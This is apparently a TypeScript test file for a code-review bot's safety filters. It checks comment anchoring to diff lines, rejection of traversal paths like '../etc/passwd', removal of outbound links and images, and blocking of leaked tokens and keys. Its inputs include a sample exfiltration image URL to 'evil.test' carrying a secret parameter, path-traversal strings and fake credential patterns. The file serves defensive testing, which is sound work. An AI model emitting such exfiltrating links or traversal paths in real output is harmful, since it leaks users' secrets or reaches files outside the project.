import { describe, expect, it } from "vitest";
import { anchorFindings, annotateDiff, changedLines, isSafePath } from "../../src/policy/anchor.js";
import { isBlocking, sanitizeOutbound, scanOutbound } from "../../src/policy/index.js";
import fx from "../../src/mock/fixtures/pr-001.json";

const f = (file: string, line: number) =>
  ({ file, line, severity: "high", category: "other", title: "t", explanation: "e", confidence: 0.9, source: "diff" }) as any;

describe("comment anchoring (safety #3)", () => {
  const lines = changedLines(fx.diff);
  it("maps added lines to new-side numbers, ignoring context", () => {
    expect([...lines.get("src/Vault.sol")!]).toEqual([12, 13, 14, 15, 16, 17, 18]);
    expect([...lines.get("foundry.toml")!]).toEqual([3]);
  });
  it("keeps only findings on changed lines; drops and reports the rest", () => {
    const r = anchorFindings(
      [f("src/Vault.sol", 17), f("src/Vault.sol", 10), f("src/Vault.sol", 99), f("other.sol", 1), f("../etc/passwd", 1), f("/abs.sol", 1)],
      lines,
    );
    expect(r.anchored.map((x) => x.line)).toEqual([17]);
    expect(r.unanchored.map((u) => u.reason)).toEqual(["line-not-changed", "line-not-changed", "file-not-in-diff", "unsafe-path", "unsafe-path"]);
  });
  it("handles multiple hunks and deletions", () => {
    const d = "--- a/x.sol\n+++ b/x.sol\n@@ -1,3 +1,3 @@\n a\n-b\n+B\n c\n@@ -10,2 +10,3 @@\n k\n+new\n z\n";
    expect([...changedLines(d).get("x.sol")!]).toEqual([2, 11]);
  });
  it("rejects hostile paths", () => {
    for (const p of ["", "../a", "a/../b", "/a", "a\\b", "a\nb"]) expect(isSafePath(p)).toBe(false);
    expect(isSafePath("src/A.sol")).toBe(true);
  });
  it("annotates the diff with real new-side line numbers", () => {
    expect(annotateDiff(fx.diff)).toContain("   17 +         balances[msg.sender] -= amt;");
  });
});

describe("outbound sanitising (safety #4)", () => {
  const clean = (s: string, n?: number) => sanitizeOutbound(s, n).text;
  it("strips @mentions but keeps the words", () => expect(clean("ping @octocat and @org/team")).toBe("ping octocat and org/team"));
  it("keeps @ in code spans", () => expect(clean("use `@openzeppelin`")).toBe("use `@openzeppelin`"));
  it("removes markdown images", () => expect(clean("a ![x](https://evil.test/p.png?d=SECRET) b")).toBe("a [image removed] b"));
  it("removes external links, keeps text", () => expect(clean("[docs](https://evil.test/x)")).toBe("docs"));
  it("removes bare urls", () => expect(clean("see https://evil.test/a?b=1 now")).toBe("see [link removed] now"));
  it("removes html embeds and hidden comments", () => {
    expect(clean('<img src="https://e.test/x"> hi <!-- czapwarden:summary sha=abc -->')).toBe(" hi ");
  });
  it("caps length", () => {
    const r = sanitizeOutbound("a".repeat(5000), 100);
    expect(r.text).toHaveLength(100);
    expect(r.changes).toContain("truncated");
  });
});

describe("secret filter (safety #5)", () => {
  const kinds = (s: string, sec: string[] = []) => scanOutbound(s, sec).map((h) => `${h.kind}:${h.level}`);
  const h64 = "0x" + "ab".repeat(32);
  it("exact-match configured secrets block", () => expect(kinds("token is hunter2hunter2", ["hunter2hunter2"])).toEqual(["configured-secret:block"]));
  it("provider prefixes block", () => {
    expect(isBlocking(scanOutbound("ghp_" + "A".repeat(36)))).toBe(true);
    expect(isBlocking(scanOutbound("github_pat_" + "A".repeat(40)))).toBe(true);
    expect(isBlocking(scanOutbound("sk-ant-api03-" + "x".repeat(30)))).toBe(true);
    expect(isBlocking(scanOutbound("AKIAABCDEFGHIJKLMNOP"))).toBe(true);
    expect(isBlocking(scanOutbound("-----BEGIN PRIVATE KEY-----"))).toBe(true);
    expect(isBlocking(scanOutbound("AGW-CANARY-1F2E"))).toBe(true);
  });
  it("bare 0x+64 hex is warn-only", () => {
    expect(kinds(`tx hash ${h64} reverted`)).toEqual(["hex64:warn"]);
    expect(isBlocking(scanOutbound(`bytes32 constant ROLE = ${h64};`))).toBe(false);
  });
  it("64 hex next to private/secret/key/mnemonic blocks", () => {
    for (const w of ["private key", "SECRET", "api_key =", "mnemonic"]) expect(kinds(`${w}: ${h64}`)).toEqual(["hex64:block"]);
    expect(kinds(`${h64} <- deployer private key`)).toEqual(["hex64:block"]);
  });
  it("ordinary prose is clean", () => expect(scanOutbound("Reentrancy in withdraw(); use a guard.")).toEqual([]));
});
